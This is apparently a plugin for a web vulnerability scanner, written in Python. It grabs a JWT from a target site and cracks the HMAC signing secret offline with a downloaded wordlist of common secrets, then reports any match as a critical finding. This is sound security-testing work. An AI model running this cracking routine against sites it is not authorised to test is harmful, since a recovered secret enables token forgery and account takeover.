import base64
import hashlib
import hmac
import json
import re

from webbuddy.sdk import Finding, Module, Option, http, wordlist

JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{0,}")

DEFAULT_URL = "https://raw.githubusercontent.com/wallarm/jwt-secrets/master/jwt.secrets.list"
DEFAULT_NAME = "jwt-secrets.txt"

FALLBACK_SECRETS = [
    "secret", "password", "123456", "admin", "jwtsecret", "supersecret",
    "changeme", "your-256-bit-secret", "key", "test", "qwerty", "letmein",
]

HASH_FNS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}


@Module(dependencies=["http-probe"],
        description="Cracks an HS-signed JWT's secret with a wordlist (offline dictionary attack)",
        options=[Option("target", "Test only this URL instead of the discovered host"),
                Option("file", "File of URLs to test, one per line"),
                Option("wordlist", "Path to a secrets wordlist (defaults to a fetched JWT-secrets list)")])
def JwtCrack(target, context):
    Url = target if target.startswith("http") else f"https://{target}"
    Response = http.Get(Url, timeout=10, rate=context.rate)
    if not Response.status:
        return []

    Token = FindToken(Response)
    if not Token or Token.count(".") != 2:
        return []

    try:
        Header = B64Json(Token.split(".")[0])
    except Exception:
        return []
    Alg = (Header.get("alg") or "").upper()
    if Alg not in HASH_FNS:
        return []  # only HMAC-signed tokens are dictionary-crackable

    Secrets = LoadSecrets(context)
    Secret = Crack(Token, Alg, Secrets)
    if Secret is None:
        return []
    return [Finding(f"JWT signed with weak secret: {Secret!r}", Url, severity="critical",
                    module="jwt-crack",
                    evidence=f"HMAC ({Alg}) secret {Secret!r} reproduces this token's signature -- "
                             f"the server's signing key is guessable, so tokens can be forged")]


def LoadSecrets(context):
    Path = context.Option("wordlist") or wordlist.Fetch(DEFAULT_URL, DEFAULT_NAME)
    if not Path:
        context.Log("jwt-crack: no wordlist (pass --wordlist or allow network fetch); using built-in fallback list")
        return FALLBACK_SECRETS
    return IterLines(Path)


def IterLines(path):
    try:
        with open(path, encoding="utf-8", errors="ignore") as File:
            for Line in File:
                Secret = Line.rstrip("\n")
                if Secret:
                    yield Secret
    except OSError:
        yield from FALLBACK_SECRETS


def Crack(token, alg, secrets):
    HashFunction = HASH_FNS[alg]
    Signing = ".".join(token.split(".")[:2]).encode()
    ActualSignature = token.split(".")[2]
    if not ActualSignature:
        return None
    for Secret in secrets:
        Candidate = B64UrlEncode(hmac.new(Secret.encode(), Signing, HashFunction).digest())
        if hmac.compare_digest(Candidate, ActualSignature):
            return Secret
    return None


def FindToken(response):
    for Source in (response.headers.get("Set-Cookie", ""), response.headers.get("Authorization", ""), response.text[:20000]):
        Match = JWT_RE.search(Source or "")
        if Match:
            return Match.group(0)
    return None


def B64Json(segment):
    Padded = segment + "=" * (-len(segment) % 4)
    return json.loads(base64.urlsafe_b64decode(Padded))


def B64UrlEncode(data):
    return base64.urlsafe_b64encode(data).decode().rstrip("=")
